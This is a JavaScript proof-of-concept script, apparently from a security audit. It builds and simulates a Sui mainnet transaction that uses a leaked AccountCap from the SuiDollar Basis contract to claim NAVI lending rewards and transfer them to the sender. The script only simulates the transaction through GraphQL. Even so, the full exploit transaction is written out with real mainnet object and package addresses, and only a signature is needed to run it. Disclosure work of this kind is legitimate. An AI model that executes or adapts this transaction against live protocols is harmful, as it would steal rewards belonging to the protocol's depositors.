// Read-only Sui mainnet PTB simulation for EX-256 (SuiDollar Basis leaked AccountCap).
// Builds the exact claim PTB, simulates it through Sui GraphQL (no signing, no broadcast).
// Usage: node simulate_claim.mjs [out.json]
import fs from 'node:fs';
import { Transaction } from '@mysten/sui/transactions';
import { SuiGraphQLClient } from '@mysten/sui/graphql';

const GQL = process.env.SUI_GRAPHQL_URL || 'https://graphql.mainnet.sui.io/graphql';
const SENDER = process.env.SUI_SENDER_ADDRESS || '0x00000000000000000000000000000000000000000000000000000000000b0b01';
const PKG_SUIDOLLAR = '0x13f41b997e6da86c71a4d68f489b017a3148e7b87124d7ac745108e7162d7efb';
const NAVI_PKG = '0xb3e30ea20b048e468ec403bce5ae63769d7b3b3ff81dbed8e4a813167bbc0089';
const CERT = '0x549e8b69270defbfafd4f94e17ec44cdbdd99820b33bda2278dea3b9a32d3f55::cert::CERT';
const USDC_POOL_KEY = 'dba34672e30cb065b1f93e3ab55318768fd6fef66c15942c9f7cb846e2f900e7::usdc::USDC';
const SUI_POOL_KEY = '0000000000000000000000000000000000000000000000000000000000000002::sui::SUI';
const OBJ = {
  MYSTRUCT: '0x34817dc91fa3a32500a4e461fb71f5b6c095417cba3d19ec00de0cf79e14eee2',
  INCENTIVE: '0x62982dad27fb10bb314b3384d5de8d2ac2d72ab2dbeae5d801dbdb9efa816c80',
  STORAGE: '0xbb4e2f4b6205c2e2a2db47aeb4f830796ec7c005f88537ee775986639bc442fe',
  REWARD_FUND: '0x7093cf7549d5e5b35bfde2177223d1050f71655c7f676a5e610ee70eb4d93b5c',
  CLOCK: '0x0000000000000000000000000000000000000000000000000000000000000006',
};
const RULES = [
  ['0xae82946d6cae4d5e7a779325394959fd7c2505405de71b2c01a2aac6ec3ab9da', USDC_POOL_KEY],
  ['0xcff23ed914830f2ed00b649dc7f784575f91921b3aba40114e31bceef839318d', USDC_POOL_KEY],
  ['0xd483f186fa678d5f93912f5960f97f29796c12902245b79b9b7a87a4ca407e5a', SUI_POOL_KEY],
];

async function gql(query) {
  const res = await fetch(GQL, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ query }) });
  const j = await res.json();
  if (j.errors) throw new Error(JSON.stringify(j.errors));
  return j.data;
}

async function main() {
  const outPath = process.argv[2];
  const summary = { graphql: GQL, simulated_sender: SENDER, commands: [] };
  summary.checkpoint_before = (await gql('{ checkpoint { sequenceNumber digest timestamp } }')).checkpoint;
  const refs = {};
  for (const [k, id] of Object.entries(OBJ)) {
    const d = await gql(`{ object(address:"${id}") { version owner { __typename ... on Shared { initialSharedVersion } } } }`);
    refs[k] = { id, version: String(d.object.version), initialSharedVersion: String(d.object.owner.initialSharedVersion) };
  }
  summary.object_refs = refs;

  for (const [k, id] of Object.entries(OBJ)) {
    // fetch current freshness for audit
    const d = await gql(`{ object(address:"${id}") { version digest } }`);
    refs[k].digest_at_sim = d.object.digest;
  }

  const tx = new Transaction();
  tx.setSender(SENDER);
  tx.setGasBudget('100000000');
  tx.setGasPrice('100');
  const my = tx.sharedObjectRef({ objectId: refs.MYSTRUCT.id, initialSharedVersion: refs.MYSTRUCT.initialSharedVersion, mutable: false });
  const inc = tx.sharedObjectRef({ objectId: refs.INCENTIVE.id, initialSharedVersion: refs.INCENTIVE.initialSharedVersion, mutable: true });
  const stor = tx.sharedObjectRef({ objectId: refs.STORAGE.id, initialSharedVersion: refs.STORAGE.initialSharedVersion, mutable: true });
  const rf = tx.sharedObjectRef({ objectId: refs.REWARD_FUND.id, initialSharedVersion: refs.REWARD_FUND.initialSharedVersion, mutable: true });
  const clock = tx.sharedObjectRef({ objectId: refs.CLOCK.id, initialSharedVersion: refs.CLOCK.initialSharedVersion, mutable: false });

  const cap = tx.moveCall({ target: `${PKG_SUIDOLLAR}::suidollar::get_account_cap`, arguments: [my] });
  const bal = tx.moveCall({
    target: `${NAVI_PKG}::incentive_v3::claim_reward_with_account_cap`,
    typeArguments: [CERT],
    arguments: [
      clock,
      inc,
      stor,
      rf,
      tx.pure.vector('string', RULES.map((r) => r[1])),
      tx.pure.vector('address', RULES.map((r) => r[0])),
      cap,
    ],
  });
  const coin = tx.moveCall({ target: '0x2::coin::from_balance', typeArguments: [CERT], arguments: [bal] });
  tx.transferObjects([coin], SENDER);
  summary.commands = [
    { n: 1, target: `${PKG_SUIDOLLAR}::suidollar::get_account_cap`, args: ['MyStruct(shared, immutable)'] },
    { n: 2, target: `${NAVI_PKG}::incentive_v3::claim_reward_with_account_cap<CERT>`, args: ['Clock', 'Incentive', 'Storage', 'RewardFund<CERT>', RULES.map((r) => r[1]), RULES.map((r) => r[0]), 'Result(0)'] },
    { n: 3, target: '0x2::coin::from_balance<CERT>', args: ['Result(1)'] },
    { n: 4, target: 'TransferObjects', args: ['Result(2)', SENDER] },
  ];

  const client = new SuiGraphQLClient({ url: GQL, network: 'mainnet' });
  tx.setGasPayment([]);
  const b64 = Buffer.from(await tx.build({ client })).toString('base64');
  summary.transaction_kind_bytes_b64_prefix = b64.slice(0, 80);
  const res = await client.core.simulateTransaction({
    transaction: Buffer.from(b64, 'base64'),
    include: { effects: true, events: true, commandResults: true },
    checksEnabled: true,
    doGasSelection: false,
  });
  if (res.$kind !== 'Transaction') {
    summary.status = 'FAILED';
    summary.error = res.FailedTransaction?.status?.error;
  } else {
    const r = res.Transaction;
    summary.status = r.status.success ? 'SUCCESS' : 'FAILED';
    summary.simulated_digest = r.digest;
    summary.gasUsed = Object.fromEntries(Object.entries(r.effects.gasUsed || {}).map(([k, v]) => [k, String(v)]));
    const g = r.effects.gasUsed || {};
    const net = BigInt(g.computationCost || 0) + BigInt(g.storageCost || 0) - BigInt(g.storageRebate || 0);
    summary.net_gas_mist = net.toString();
    summary.net_gas_sui = Number(net) / 1e9;
    summary.events = (r.events || []).map((e) => ({ type: e.eventType, json: e.json ?? null }));
    const claimedEvent = (r.events || []).find((e) => (e.eventType || '').includes('RewardClaimed'));
    summary.reward_claimed_event = claimedEvent ? { type: claimedEvent.eventType, json: claimedEvent.json } : null;
    const evJson = claimedEvent?.json;
    summary.total_claimed_raw = evJson ? String(evJson.total_claimed) : null;
    summary.total_claimed_vsui = evJson ? Number(evJson.total_claimed) / 1e9 : null;
    summary.command_results = (res.commandResults || []).map((cr) => ({
      returnValues: (cr.returnValues || []).map((rv) => (rv.bcs ? Buffer.from(rv.bcs).toString('hex') : null)),
      mutatedReferences: (cr.mutatedReferences || []).map((mr) => (mr.bcs ? Buffer.from(mr.bcs).toString('hex') : null)),
    }));
  }
  summary.checkpoint_after = (await gql('{ checkpoint { sequenceNumber digest timestamp } }')).checkpoint;
  summary.simulated_at_utc = new Date().toISOString();
  if (outPath) fs.writeFileSync(outPath, JSON.stringify(summary, null, 2));
  console.log(JSON.stringify(summary, null, 2));
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
